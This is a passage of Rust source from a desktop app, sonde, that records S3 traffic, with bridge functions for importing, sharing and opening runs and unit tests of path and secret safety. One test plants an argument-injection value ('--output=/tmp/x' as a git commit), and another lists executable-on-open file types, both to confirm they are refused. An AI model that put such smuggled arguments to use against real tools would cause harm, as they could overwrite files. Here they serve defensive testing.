    /// after }` (`before` null: a new file), or null where none is offered.
    pub async fn toml_plan(path: String) -> Result<JsonValue, String> {
        tokio::task::spawn_blocking(move || {
            Ok(match toml_plan_of(&path)? {
                Some((file, before, after, _)) => json!({
                    "file": file.to_string_lossy(),
                    "place": home_short(&file),
                    "before": before,
                    "after": after,
                }),
                None => JsonValue::Null,
            })
        })
        .await
        .map_err(err_msg)?
    }

    /// Writes the `sonde.toml` [`Runs::toml_plan`] showed, only if it is
    /// still the one shown: the same file, its text before as it was shown
    /// (none there, for a new one) and after. Written whole, in one step (a
    /// file beside it, flushed, renamed over it): `{ file, place }`.
    pub async fn toml_write(
        path: String,
        file: String,
        before: Option<String>,
        after: String,
    ) -> Result<JsonValue, String> {
        tokio::task::spawn_blocking(move || {
            let (f, b, a, set) = toml_plan_of(&path)?
                .filter(|(f, b, a, _)| f == Path::new(&file) && *b == before && *a == after)
                .ok_or_else(|| err_msg("the file has changed since it was shown: not written"))?;
            // (a new file that appeared meanwhile is not written over)
            if b.is_none() && f.exists() {
                return Err(err_msg(
                    "the file has changed since it was shown: not written",
                ));
            }
            sonde_analysis::fixedit::write_whole(&f, &a)
                .map_err(|e| err_msg(format!("{}: {e}", f.display())))?;
            // the program's baseline, this run, where it had none (as `check --init`)
            if set {
                Runs::set_baseline(path.clone(), true)?;
            }
            Ok(json!({ "file": f.to_string_lossy(), "place": home_short(&f) }))
        })
        .await
        .map_err(err_msg)?
    }

    /// Undoes the edit [`Runs::fix_apply`] made and numbered `id`, while its
    /// line is still the one written; an edit not made here is refused.
    pub fn fix_undo(id: u32) -> Result<bool, String> {
        let e = FIXES
            .lock()
            .get(&id)
            .cloned()
            .ok_or_else(|| err_msg("no such edit was made here: not undone"))?;
        sonde_analysis::fixedit::undo(&e).map_err(err_msg)?;
        FIXES.lock().remove(&id);
        Ok(true)
    }

    /// The commands `cwd` likely runs (a Makefile's targets, package.json's
    /// scripts, pyproject's entry points, Python programs, `go run .`,
    /// `cargo run`), the likeliest first: `[{ command, from }]`, none when
    /// nothing is found.
    pub async fn suggest(cwd: String) -> Result<JsonValue, String> {
        tokio::task::spawn_blocking(move || {
            let dir = Path::new(&cwd);
            if cwd.trim().is_empty() || !dir.is_dir() {
                return json!([]);
            }
            to_json(sonde_core::commands::suggested(dir, cfg!(windows)))
        })
        .await
        .map_err(err_msg)
    }

    /// Writes the example run (a real SlateDB run, recorded with
    /// `sonde run`) to the runs directory; its path.
    pub fn example() -> Result<String, String> {
        const EXAMPLE: &[u8] = include_bytes!("../../analysis/tests/fixtures/slatedb.sonde");
        let dir = sonde().paths().runs();
        std::fs::create_dir_all(&dir).map_err(err_msg)?;
        let path = dir.join("example-slatedb.sonde");
        // a real recording (SlateDB on RustFS), named as a user would have
        // run it rather than from the build tree that made it
        let text = String::from_utf8_lossy(EXAMPLE)
            .replace(
                "\"command\":\"tools/gen-slatedb/target/release/gen-slatedb s3://slate\"",
                "\"command\":\"gen-slatedb s3://slate\"",
            )
            .replace("\"endpoint\":\"adhoc\"", "\"endpoint\":\"rustfs\"");
        reqlog::private::write(&path, text).map_err(err_msg)?;
        // a finished run, kept as every other is: compressed, so the
        // list reads its shape (an open file being written has none)
        sonde_analysis::run::compress(&path).map_err(err_msg)?;
        Ok(path.to_string_lossy().into_owned())
    }

    /// Adds a run file the user picked (its name and text) to the
    /// runs directory, if it reads as one; its new path. The copy stays
    /// someone else's run ([`Origin::Elsewhere`]).
    pub fn import(name: String, text: String) -> Result<String, String> {
        import_in(&sonde().paths().runs(), &name, &text)
    }

    /// The system's open dialog for a run or a log of traffic (`kinds`:
    /// the two file types' names, as the app says them), the file added as
    /// [`Runs::import_path`]: read here, never through the app's script
    /// engine, however large. `None` when cancelled.
    pub async fn pick(runs_kind: String, traffic_kind: String) -> Result<Option<String>, String> {
        use nsh_core::file_dialog::{FileDialog, FileFilter};
        let picked = FileDialog::new()
            .filter(FileFilter::new(runs_kind, ["sonde"]))
            .filter(FileFilter::new(
                traffic_kind,
                ["log", "txt", "json", "jsonl", "har"],
            ))
            .open_file()
            .await?;
        let Some(path) = picked else {
            return Ok(None);
        };
        Self::import_path(path.to_string_lossy().into_owned())
            .await
            .map(Some)
    }

    /// The system's folder dialog, for the folder a program runs in. `None`
    /// when cancelled.
    pub async fn pick_folder() -> Result<Option<String>, String> {
        let picked = nsh_core::file_dialog::FileDialog::new()
            .open_folder()
            .await?;
        Ok(picked.map(|p| p.to_string_lossy().into_owned()))
    }

    /// Adds a run file at `path` (dropped on the window, opened from the
    /// system or a link) to the runs directory, as [`Runs::import`]; one
    /// already there is opened as it is. Read off the interface's thread,
    /// however large.
    pub async fn import_path(path: String) -> Result<String, String> {
        tokio::task::spawn_blocking(move || import_file(&path))
            .await
            .map_err(err_msg)?
    }

    /// Gives a run a title of the user's (an empty one takes it away).
    pub fn rename(path: String, title: String) -> Result<bool, String> {
        let (p, _) = own_run(&path)?;
        let title = title.trim();
        let title = (!title.is_empty()).then(|| title.chars().take(200).collect());
        sonde_analysis::index::set(&p, sonde_analysis::index::Change::Title(title));
        Ok(true)
    }

    /// Removes a run file (not the one being recorded): to the system's
    /// trash, so it can come back; deleted where there is none.
    pub async fn remove(path: String) -> Result<bool, String> {
        let (p, _) = own_run(&path)?;
        if RECORDING.lock().as_ref().is_some_and(|r| r.path == p) {
            return Err(err_msg("this run is being recorded: stop it first"));
        }
        if TRIAL_OF.lock().as_ref().is_some_and(|t| t == &p) {
            return Err(err_msg("a trial of this run is running: stop it first"));
        }
        let abs = std::path::absolute(&p).map_err(err_msg)?;
        // to the trash, which gives it back; deleted only where there is
        // no trash at all (a terminal, a test host), never because moving failed
        if let Err(e) = nsh_core::element::move_to_trash(abs).await {
            if !no_trash(&e) {
                return Err(err_msg(format!("could not move it to the trash: {e}")));
            }
            std::fs::remove_file(&p).map_err(err_msg)?;
        }
        // its trials go with it, its page, and all its index kept of it
        sonde_analysis::trial::remove(&p);
        let _ = std::fs::remove_file(sonde().paths().shared_page(&path));
        forget(&p);
        sonde_analysis::index::set(&p, sonde_analysis::index::Change::Gone);
        // and the command it was typed as, a secret perhaps
        let _ = sonde_analysis::typed::compact(&sonde().paths().runs());
        Ok(true)
    }

    /// Opens the file a finding's code place names (`etl/load.py:212 read`):
    /// the place is text the recorded program (or whoever shared the run)
    /// wrote, so only a regular file inside the folder the run ran in,
    /// and not one that runs, is opened; anything else is shown in the file
    /// manager, never run.
    pub async fn open_code(run: String, place: String) -> Result<(), String> {
        let dir = header_of(Path::new(&run))
            .and_then(|h| h.cwd)
            .ok_or_else(|| err_msg("the run does not say which folder it ran in"))?;
        match code_target(Path::new(&dir), &place)? {
            CodeTarget::Open(p) => nsh_core::element::open_path(p).await,
            CodeTarget::Reveal(p) => nsh_core::element::reveal_path(p).await,
        }
    }

    /// Opens a page sonde wrote ([`Runs::share`]) in the system's browser:
    /// restricted to `.html` files inside sonde's shared directory so the
    /// bridge can never launch arbitrary local files.
    pub async fn open_page(path: String) -> Result<(), String> {
        let shared = sonde()
            .paths()
            .shared()
            .canonicalize()
            .map_err(|_| err_msg("no shared page to open"))?;
        let abs = Path::new(&path)
            .canonicalize()
            .map_err(|e| err_msg(format!("{path}: {e}")))?;
        let is_html = abs
            .extension()
            .and_then(|e| e.to_str())
            .is_some_and(|e| e.eq_ignore_ascii_case("html"));
        if !abs.starts_with(&shared) || !abs.is_file() || !is_html {
            return Err(err_msg(
                "only a shared HTML page written by sonde can be opened",
            ));
        }
        nsh_core::element::open_path(abs).await
    }

    /// Shows `path` (a run, or a folder sonde wrote) selected in the
    /// file manager.
    pub async fn reveal(path: String) -> Result<(), String> {
        let abs = std::path::absolute(Path::new(&path)).map_err(err_msg)?;
        nsh_core::element::reveal_path(abs).await
    }

    /// Writes a run as one web page (what `sonde share` writes) under the
    /// data directory: `{ file }`, the page, for [`Runs::open_page`] to open. The page is the same views as the app,
    /// read-only, for anyone it is sent to.
    pub async fn share(path: String) -> Result<JsonValue, String> {
        if !sonde_analysis::share::has_viewer() {
            return Err(err_msg(
                "this build has no web viewer: `sonde share` makes the page",
            ));
        }
        let file = sonde().paths().shared_page(&path);
        let page = file.clone();
        tokio::task::spawn_blocking(move || {
            let run = full_run(&path).map_err(std::io::Error::other)?;
            let prices = crate::state::request_prices_for(&run.header.endpoint);
            std::fs::create_dir_all(page.parent().expect("a folder"))?;
            // written whole beside it, then put in its place: a page half written is never opened
            let part = page.with_extension("html.part");
            let review = sonde_analysis::review::load(Path::new(&path));
            let written = std::fs::File::create(&part).and_then(|f| {
                sonde_analysis::share::write_page(&run, None, &prices, None, review.as_ref(), f)
            });
            written
                .and_then(|()| std::fs::rename(&part, &page))
                .inspect_err(|_| {
                    let _ = std::fs::remove_file(&part);
                })
        })
        .await
        .map_err(err_msg)?
        .map_err(err_msg)?;
        let abs = std::path::absolute(&file).map_err(err_msg)?;
        Ok(json!({ "file": abs.to_string_lossy() }))
    }

    /// The app is quitting: ends the program being recorded and a running
    /// trial, and writes the recording as a finished run, within the
    /// 200 ms a quitting app has. `{ program, trial, run }`: whether a
    /// program was ended, whether a trial was, and the run written (none
    /// for a trial, which keeps nothing when it is cut short).
    pub async fn quit() -> JsonValue {
        end_for_quit().await
    }

    /// Stops the recording begun with no program ([`Runs::start`]; a
    /// program's ends with it): its run file's path, once the file is whole
    /// (the requests in flight answered, five seconds at most). None: no
    /// such recording.
    pub async fn stop() -> Option<String> {
        let r = RECORDING.lock().take_if(|r| r.bare)?;
        background(r.finish()).await.ok().map(|(path, _)| path)
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::Write;

    /// The tests that start, stop or try a program: one at a time, as the
    /// app runs them.
    static ONE_PROGRAM: tokio::sync::Mutex<()> = tokio::sync::Mutex::const_new(());

    /// Where a program runs as it is: its own replays alone, the newest of
    /// each store, from a run of it or from a replay of one; one kept before
    /// 46.0 says no fit.
    #[test]
    fn a_programs_stores_are_its_newest_replays() {
        use sonde_analysis::index::{Change, set};
        let dir = std::env::temp_dir().join(format!("sonde-coverage-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let replay = |name: &str, store: &str, of: &str, day: u32, tried: JsonValue| {
            let mut h = RunHeader::new(store, "http://s3", "", Some(format!("replay of {of}")));
            h.created = format!("2026-03-{day:02}T10:00:00Z").parse().unwrap();
            let path = dir.join(name);
            std::fs::write(&path, serde_json::to_string(&h).unwrap() + "\n").unwrap();
            set(&path, Change::Tried(tried));
        };
        let all = json!({"requests": 5, "compared": 5, "differ": 0});
        replay(
            "a.sonde",
            "ceph",
            "python etl.py",
            1,
            json!({"requests": 5, "compared": 5, "differ": 2}),
        );
        replay("b.sonde", "ceph", "python etl.py", 3, all.clone());
        replay("c.sonde", "ceph", "python etl.py", 2, all.clone());
        replay(
            "d.sonde",
            "rustfs",
            "python etl.py",
            1,
            json!({"requests": 5, "compared": 5}),
        );
        replay("e.sonde", "minio", "python other.py", 1, all);
        let of = |command: &str| {
            coverage_of(
                &RunHeader::new("aws", "http://s3", "", Some(command.into())),
                &[],
                &dir,
            )
        };
        let said = of("python etl.py");
        let stores = said["stores"].as_array().unwrap();
        assert_eq!(stores.len(), 2, "{said}");
        assert_eq!(stores[0]["endpoint"], "ceph", "{said}");
        assert!(
            stores[0]["run"].as_str().unwrap().ends_with("b.sonde"),
            "{said}"
        );
        assert_eq!(stores[0]["differ"], 0, "{said}");
        assert_eq!(stores[1]["endpoint"], "rustfs", "{said}");
        assert_eq!(stores[1]["fit"], JsonValue::Null, "{said}");
        assert_eq!(of("replay of python etl.py")["stores"], said["stores"]);
        assert_eq!(of("python new.py"), JsonValue::Null);
        std::fs::remove_dir_all(&dir).unwrap();
    }

    /// Copy CI's step names the store as the run reached it, and a run of
    /// no program of its own has none.
    #[test]
    fn a_runs_ci_step_is_its_programs_only() {
        let mut h = RunHeader::new("adhoc", "http://s3", "", Some("python etl.py".into()));
        h.path_style = true;
        h.ca_file = Some("certs/ca.pem".into());
        let ci = ci_of(Path::new("/nonexistent"), &h, "r.sonde");
        assert!(
            ci["step"].as_str().unwrap().ends_with(
                "run-args: \"--url ${{ vars.S3_URL }} --path-style --ca-file certs/ca.pem\""
            ),
            "{ci}"
        );
        assert_eq!(ci["hidden"], false, "{ci}");
        // a secret is the repository's, or hidden to be replaced: never written
        h.command = Some("AWS_SECRET_ACCESS_KEY=abc python etl.py --password=x".into());
        let ci = ci_of(Path::new("/nonexistent"), &h, "r.sonde");
        let step = ci["step"].as_str().unwrap();
        assert!(
            step.contains("    run: \"python etl.py --password=…\"\n")
                && step.contains(
                    "\n  env:\n    AWS_SECRET_ACCESS_KEY: ${{ secrets.AWS_SECRET_ACCESS_KEY }}"
                )
                && !step.contains("abc"),
            "{step}"
        );
        assert_eq!(ci["hidden"], true, "{ci}");
        for import in [
            "logs of s3://b/logs/",
            "imported from x.log",
            "replay of r.sonde",
        ] {
            h.command = Some(import.into());
            assert!(
                ci_of(Path::new("/nonexistent"), &h, "r.sonde").is_null(),
                "{import}"
            );
        }
    }

    #[test]
    fn the_tours_job_is_played_only_on_the_demo_store() {
        assert!(demo_job(sonde_core::tour::COMMAND, "demo"));
        assert!(demo_job(
            &format!(" {} ", sonde_core::tour::COMMAND),
            "demo"
        ));
        // elsewhere it is a command like any: the shell runs it
        assert!(!demo_job(sonde_core::tour::COMMAND, "minio"));
        assert!(!demo_job("python3 export.py", "demo"));
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn stop_pressed_while_a_program_starts_ends_it_as_it_runs() {
        let _one = ONE_PROGRAM.lock().await;
        // nothing starting or running: a stop does nothing, and says so
        assert!(!Runs::kill());
        let launch = Launch::begin().unwrap();
        assert!(Launch::begin().is_none(), "one program at a time");
        // pressed while the recording begins, before the program runs
        assert!(Runs::kill());
        let (_, exit, running) = crate::run::spawn("sleep 30", None, &[], &[], 80, 24).unwrap();
        assert!(launch.hold(running), "ended as soon as it ran");
        let ended = tokio::time::timeout(std::time::Duration::from_secs(5), exit).await;
        assert!(ended.is_ok(), "the program was ended");
        RUNNING.lock().take();
        // a start that failed takes its stop with it
        let launch = Launch::begin().unwrap();
        assert!(Runs::kill());
        drop(launch);
        let (_, exit, running) = crate::run::spawn("sleep 1", None, &[], &[], 80, 24).unwrap();
        assert!(!Launch::begin().unwrap().hold(running));
        assert!(
            tokio::time::timeout(std::time::Duration::from_millis(300), exit)
                .await
                .is_err()
        );
        RUNNING.lock().take();
    }

    /// Stop interrupts first; a program that ignores it is killed at the
    /// second press (or once the grace has passed).
    #[cfg(unix)]
    #[tokio::test]
    async fn stop_interrupts_and_a_second_press_kills() {
        let _one = ONE_PROGRAM.lock().await;
        let launch = Launch::begin().unwrap();
        let (mut out, exit, running) = crate::run::spawn(
            "trap 'echo interrupted' INT; echo ready; while :; do sleep 0.05; done",
            None,
            &[],
            &[],
            80,
            24,
        )
        .unwrap();
        assert!(!launch.hold(running));
        let mut seen = String::new();
        while !seen.contains("ready") {
            seen.push_str(&String::from_utf8_lossy(&out.recv().await.unwrap()));
        }
        assert!(Runs::kill());
        while !seen.contains("interrupted") {
            seen.push_str(&String::from_utf8_lossy(&out.recv().await.unwrap()));
        }
        let mut exit = exit;
        assert!(
            tokio::time::timeout(std::time::Duration::from_millis(300), &mut exit)
                .await
                .is_err(),
            "it answered the interrupt and runs on"
        );
        assert!(Runs::kill());
        let code = tokio::time::timeout(std::time::Duration::from_secs(5), exit).await;
        assert_eq!(code.unwrap().unwrap(), Some(137), "killed");
        RUNNING.lock().take();
    }

    #[tokio::test]
    async fn between_a_trials_scenarios_nothing_else_starts_and_the_refusal_is_the_apps_to_say() {
        use std::sync::atomic::Ordering::SeqCst;
        let _one = ONE_PROGRAM.lock().await;
        // a trial at work, between two scenarios: no program runs and nothing records
        TRYING.store(true, SeqCst);
        // (what a program's run begins with, as Run and Record… do)
        let ran = begin(
            "nowhere".into(),
            String::new(),
            Some("true".into()),
            None,
            None,
        )
        .await;
        let recorded = Runs::start("nowhere".into(), None).await;
        TRYING.store(false, SeqCst);
        for refused in [ran.err(), recorded.err()] {
            let e: JsonValue = serde_json::from_str(&refused.expect("refused")).unwrap();
            assert_eq!(e["kind"], "busy", "{e}");
        }
        // a Stop for a recording with no program ends nothing else
        assert_eq!(Runs::stop().await, None);
    }

    #[test]
    fn the_cursors_question_is_found_when_two_reads_split_it() {
        let mut asks = CursorAsks::default();
        assert_eq!(asks.asked("hello\x1b[6n"), 1);
        assert_eq!(asks.asked("more"), 0, "a question is answered once");
        // split at every place it can be
        for at in 1..ASKS_CURSOR.len() {
            let mut asks = CursorAsks::default();
            let (a, b) = ASKS_CURSOR.split_at(at);
            assert_eq!(asks.asked(&format!("starting{a}")), 0, "{at}");
            assert_eq!(asks.asked(&format!("{b}then")), 1, "{at}");
        }
        // over three reads, and a piece that begins it but does not go on
        let mut asks = CursorAsks::default();
        assert_eq!(asks.asked("\x1b"), 0);
        assert_eq!(asks.asked("["), 0);
        assert_eq!(asks.asked("6n\x1b[6n"), 2);
        assert_eq!(asks.asked("\x1b["), 0);
        assert_eq!(asks.asked("1;1H"), 0);
        assert_eq!(asks.asked("6n"), 0, "what was carried was not the question");
        // the text around it is no part of what is carried
        let mut asks = CursorAsks::default();
        assert_eq!(asks.asked("日本\x1b[6"), 0);
        assert_eq!(asks.asked("n語"), 1);
    }

    #[test]
    fn the_example_run_has_a_shape_for_the_list_once_it_is_kept_as_finished() {
        const EXAMPLE: &[u8] = include_bytes!("../../analysis/tests/fixtures/slatedb.sonde");
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("example-slatedb.sonde");
        std::fs::write(&path, EXAMPLE).unwrap();
        // a file still open (not compressed) is still growing: no shape yet
        assert!(shape_of(&path).is_empty());
        // as `example()` keeps it: every request in one of the slices
        sonde_analysis::run::compress(&path).unwrap();
        let shape = shape_of(&path);
        assert_eq!(shape.len(), SHAPE_BINS);
        assert_eq!(shape.iter().sum::<u32>(), 172);
    }

    #[test]
    fn a_code_place_opens_only_a_file_of_the_run_and_never_one_that_runs() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().canonicalize().unwrap();
        std::fs::create_dir_all(root.join("etl")).unwrap();
        std::fs::write(root.join("etl/load.py"), "x").unwrap();
        std::fs::write(root.join("run.sh"), "x").unwrap();
        let outside = tempfile::NamedTempFile::new().unwrap();
        // a .py is opened, except on Windows, where opening runs it
        let load = root.join("etl").join("load.py");
        assert_eq!(
            code_target(&root, "etl/load.py:212 read").unwrap(),
            if cfg!(windows) {
                CodeTarget::Reveal(load)
            } else {
                CodeTarget::Open(load)
            }
        );
        assert_eq!(
            code_target(&root, "run.sh:1 main").unwrap(),
            CodeTarget::Reveal(root.join("run.sh"))
        );
        let o = outside.path().canonicalize().unwrap();
        assert_eq!(
            code_target(&root, &format!("{}:3 f", o.display())).unwrap(),
            CodeTarget::Reveal(o)
        );
        assert!(code_target(&root, "../../nothing-here.py:1 f").is_err());
    }

    #[test]
    fn a_code_place_opens_source_and_text_and_only_shows_the_rest() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().canonicalize().unwrap();
        for name in [
            "a.rs",
            "notes.MD",
            "tool",
            "x.hta",
            "x.pyw",
            "x.terminal",
            "x.desktop",
        ] {
            std::fs::write(root.join(name), "x").unwrap();
        }
        let target = |n: &str| code_target(&root, &format!("{n}:1 f")).unwrap();
        assert_eq!(target("a.rs"), CodeTarget::Open(root.join("a.rs")));
        assert_eq!(target("notes.MD"), CodeTarget::Open(root.join("notes.MD")));
        // not on the list, whatever a deny-list would have missed
        for n in ["tool", "x.hta", "x.pyw", "x.terminal", "x.desktop"] {
            assert_eq!(target(n), CodeTarget::Reveal(root.join(n)), "{n}");
        }
        // what Windows runs when opened is shown there
        use sonde_analysis::code::opens;
        assert!(opens("py", false) && !opens("py", true));
        assert!(opens("JS", false) && !opens("js", true));
        assert!(opens("rs", true) && !opens("exe", false));
    }

    #[test]
    fn a_run_that_names_a_folder_elsewhere_opens_nothing() {
        use sonde_analysis::code::remote;
        assert!(remote(r"\\host\share\etl"));
        assert!(remote("//host/share"));
        assert!(remote(r"\\?\UNC\host\share"));
        assert!(!remote(r"\\?\C:\work"));
        assert!(!remote("/home/me/work") && !remote(r"C:\work"));
        // refused before the path is looked at
        let e = code_target(Path::new("//host/share"), "load.py:1 f").unwrap_err();
        assert!(e.contains("another machine"), "{e}");
        let dir = tempfile::tempdir().unwrap();
        assert!(code_target(dir.path(), "//host/share/load.py:1 f").is_err());
        // a run that says it ran in the whole disk: nothing is "inside" it
        let root = dir.path().canonicalize().unwrap();
        std::fs::write(root.join("load.py"), "x").unwrap();
        let top = root.ancestors().last().unwrap();
        assert_eq!(
            code_target(top, &format!("{}:1 f", root.join("load.py").display())).unwrap(),
            CodeTarget::Reveal(root.join("load.py"))
        );
    }

    /// The app's trial is refused as `sonde run --trial` is: a program that
    /// writes, with no place of its own for each run, on a store that is
    /// not the demo's.
    #[test]
    fn a_trial_whose_runs_would_write_to_one_place_asks_first_off_the_demo_store() {
        use sonde_analysis::run::RunHeader;
        let run = |endpoint: &str, command: &str, method: &str| RunFile {
            header: RunHeader::new(endpoint, "http://s3", "", Some(command.into())),
            records: vec![reqlog::Record {
                method: method.into(),
                kind: "PutObject".into(),
                bucket: Some("b".into()),
                key: Some("out/state".into()),
                status: Some(200),
                ..Default::default()
            }],
            logs: Vec::new(),
            vitals: Default::default(),
            afresh: false,
        };
        let asks = |endpoint: &str, command: &str, method: &str| {
            let s = run(endpoint, command, method);
            let plan = sonde_analysis::trial_plan::of(&s, Path::new("/nonexistent")).unwrap();
            shares_place(&plan, &s)
        };
        assert!(asks("minio", "python job.py", "PUT"));
        assert!(!asks("demo", "python job.py", "PUT"));
        assert!(!asks("minio", "python job.py s3://b/{trial}/", "PUT"));
        assert!(!asks("minio", "python job.py", "GET"), "it only reads");
    }

    #[test]
    fn an_unknown_recording_policy_is_refused_not_allowed() {
        assert_eq!(policy_of("allow").unwrap(), Policy::Allow);
        // a program does with its data what it would without sonde
        assert_eq!(policy_of("").unwrap(), Policy::Allow);
        assert_eq!(policy_of("no-delete").unwrap(), Policy::NoDelete);
        assert_eq!(policy_of("read-only").unwrap(), Policy::ReadOnly);
        assert!(policy_of("readonly").unwrap_err().contains("readonly"));
        assert!(policy_of("no_delete").is_err());
    }

    #[test]
    fn a_projects_policy_narrows_the_one_asked_and_never_widens_it() {
        let t = tempfile::tempdir().unwrap();
        std::fs::create_dir_all(t.path().join(".git")).unwrap();
        let at = |asked| run_policy(Some(asked), Some(t.path()));
        assert_eq!(at(Policy::Allow).unwrap(), Policy::Allow);
        assert_eq!(run_policy(None, Some(t.path())).unwrap(), Policy::Allow);
        let file = t.path().join("sonde.toml");
        std::fs::write(&file, "[record]\npolicy = \"read-only\"\n").unwrap();
        assert_eq!(at(Policy::Allow).unwrap(), Policy::ReadOnly);
        std::fs::write(&file, "[record]\npolicy = \"allow\"\n").unwrap();
        assert_eq!(at(Policy::NoDelete).unwrap(), Policy::NoDelete);
        // none asked: the project's
        assert_eq!(run_policy(None, Some(t.path())).unwrap(), Policy::Allow);
        // what the command line refuses, the app refuses
        std::fs::write(&file, "[record]\npolicy = \"all\"\n").unwrap();
        assert!(at(Policy::Allow).unwrap_err().contains("one of allow"));
        assert_eq!(
            run_policy(Some(Policy::Allow), None).unwrap(),
            Policy::Allow
        );
    }

    #[test]
    fn the_code_between_two_runs_with_the_later_findings_on_their_lines() {
        use reqlog::Sink;
        let dir = tempfile::tempdir().unwrap();
        let repo = dir.path().join("repo");
        std::fs::create_dir_all(repo.join("etl")).unwrap();
        let git = |args: &[&str]| {
            let ok = std::process::Command::new("git")
                .arg("-C")
                .arg(&repo)
                .args([
                    "-c",
                    "user.name=t",
                    "-c",
                    "user.email=t@t",
                    "-c",
                    "commit.gpgsign=false",
                ])
                .args(args)
                .output()
                .unwrap();
            assert!(
                ok.status.success(),
                "{}",
                String::from_utf8_lossy(&ok.stderr)
            );
            String::from_utf8_lossy(&ok.stdout).trim().to_string()
        };
        git(&["init", "-q"]);
        std::fs::write(repo.join("etl/load.py"), "a = 1\nread()\n").unwrap();
        git(&["add", "."]);
        git(&["commit", "-qm", "one"]);
        let one = git(&["rev-parse", "HEAD"]);
        std::fs::write(
            repo.join("etl/load.py"),
            "a = 1\nfor k in keys:\n    read(k)\n",
        )
        .unwrap();
        git(&["commit", "-qam", "two"]);
        let two = git(&["rev-parse", "HEAD"]);
        let run = |name: &str, commit: &str, n: u64| {
            let path = dir.path().join(name);
            let mut h = RunHeader::new("ep", "http://s3", "", Some("python etl/load.py".into()));
            h.cwd = Some(repo.to_string_lossy().into_owned());
            h.git = Some(sonde_analysis::run::GitStamp {
                commit: commit.into(),
                branch: None,
                dirty: false,
            });
            let w = RunWriter::create(&path, &h).unwrap();
            for i in 0..n {
                w.write(&reqlog::Record {
                    id: i + 1,
                    time: chrono::Utc::now(),
                    kind: "GetObject".into(),
                    method: "GET".into(),
                    bucket: Some("b".into()),
                    key: Some("hot".into()),
                    status: Some(200),
                    latency_ms: 2.0,
                    lists: reqlog::Lists {
                        request_headers: vec![reqlog::Header::new(
                            "x-sonde-caller",
                            "etl/load.py:3 main",
                        )],
                        ..Default::default()
                    }
                    .into(),
                    ..Default::default()
                });
            }
            drop(w);
            path.to_string_lossy().into_owned()
        };
        let a = run("a.sonde", &one, 1);
        let b = run("b.sonde", &two, 30);
        let c = code_change_of(&a, &b).unwrap();
        assert_eq!(c["files"][0]["path"], "etl/load.py");
        assert!(
            c["files"][0]["new"]
                .as_str()
                .unwrap()
                .contains("for k in keys")
        );
        assert_eq!(c["files"][0]["notes"][0]["line"], 3, "{c:#}");
        // a commit that is not one is never handed to git
        let mut bad = RunHeader::new("ep", "http://s3", "", None);
        bad.git = Some(sonde_analysis::run::GitStamp {
            commit: "--output=/tmp/x".into(),
            branch: None,
            dirty: false,
        });
        bad.cwd = Some(repo.to_string_lossy().into_owned());
        let p = dir.path().join("bad.sonde");
        drop(RunWriter::create(&p, &bad).unwrap());
        assert!(code_change_of(&a, &p.to_string_lossy()).is_err());
    }

    /// History's "Write sonde.toml…": the file `check --init` writes, shown
    /// first, written as shown and only so; a file changed since is refused.
    #[tokio::test]
    async fn the_sonde_toml_is_written_as_shown_and_only_so() {
        use reqlog::Sink;
        let dir = tempfile::tempdir().unwrap();
        let repo = dir.path().join("repo");
        std::fs::create_dir_all(repo.join(".git")).unwrap();
        let path = dir.path().join("r.sonde");
        let mut h = RunHeader::new("ep", "http://s3", "", Some("python etl.py".into()));
        h.cwd = Some(repo.to_string_lossy().into_owned());
        let w = RunWriter::create(&path, &h).unwrap();
        for i in 0..5 {
            w.write(&reqlog::Record {
                id: i + 1,
                time: chrono::Utc::now(),
                kind: "GetObject".into(),
                method: "GET".into(),
                bucket: Some("b".into()),
                key: Some("hot".into()),
                status: Some(200),
                latency_ms: 2.0,
                ..Default::default()
            });
        }
        drop(w);
        // before being recorded by this sonde, a run from elsewhere is refused
        assert!(
            Runs::toml_plan(path.to_string_lossy().into_owned())
                .await
                .unwrap()
                .is_null()
        );
        let runs_dir = sonde().paths().runs();
        std::fs::create_dir_all(&runs_dir).unwrap();
        let digest = sonde_analysis::index::digest_of(&path).unwrap();
        sonde_analysis::index::note_recorded(&runs_dir, &path, digest);
        sonde_analysis::index::note_elsewhere(&runs_dir, &path);
        let path = path.to_string_lossy().into_owned();
        let plan = Runs::toml_plan(path.clone()).await.unwrap();
        assert!(plan["before"].is_null(), "{plan:#}");
        let file = plan["file"].as_str().unwrap().to_string();
        let after = plan["after"].as_str().unwrap().to_string();
        assert!(
            file.ends_with("sonde.toml") && after.contains("[check]"),
            "{plan:#}"
        );
        // not as shown: refused, nothing written
        let refused = Runs::toml_write(path.clone(), file.clone(), None, format!("{after}#")).await;
        assert!(refused.is_err() && !Path::new(&file).exists());
        Runs::toml_write(path.clone(), file.clone(), None, after.clone())
            .await
            .unwrap();
        assert_eq!(std::fs::read_to_string(&file).unwrap(), after);
        // written again from the same showing: the file is there now, refused
        assert!(
            Runs::toml_write(path.clone(), file.clone(), None, after.clone())
                .await
                .is_err()
        );
    }

    #[test]
    fn a_finished_run_from_elsewhere_reads_as_its_text() {
        use reqlog::Sink;
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("ci.sonde");
        let w = RunWriter::create(&path, &RunHeader::new("ep", "http://s3", "", None)).unwrap();
        w.write(&reqlog::Record {
            id: 1,
            kind: "GetObject".into(),
            ..Default::default()
        });
        drop(w);
        sonde_analysis::run::compress(&path).unwrap();
        let bytes = std::fs::read(&path).unwrap();
        assert!(bytes.starts_with(&[0x1f, 0x8b]));
        let text = |p: &Path| {
            let mut t = String::new();
            std::io::Read::read_to_string(&mut content_of(p).unwrap(), &mut t).unwrap();
            t
        };
        assert!(
            text(&path).starts_with("{\"format\":\"sonde-run\""),
            "{}",
            text(&path)
        );
        let plain = dir.path().join("plain");
        std::fs::write(&plain, "plain").unwrap();
        assert_eq!(text(&plain), "plain");
    }

    /// A file opened in the app is read as a stream, as `sonde import`
    /// reads one, and is the same import as its text dropped on the app: a
    /// run (gzip as a finished one is) and a log of traffic alike.
    #[test]
    fn a_file_opened_is_streamed_and_is_the_import_its_text_is() {
        use reqlog::Sink;
        let data = tempfile::tempdir().unwrap();
        let dir = data.path().join("runs");
        let other = tempfile::tempdir().unwrap();
        // a finished run from elsewhere
        let run = other.path().join("ci.sonde");
        let w = RunWriter::create(&run, &RunHeader::new("ep", "http://s3", "", None)).unwrap();
        w.write(&reqlog::Record {
            id: 1,
            kind: "GetObject".into(),
            ..Default::default()
        });
        drop(w);
        sonde_analysis::run::compress(&run).unwrap();
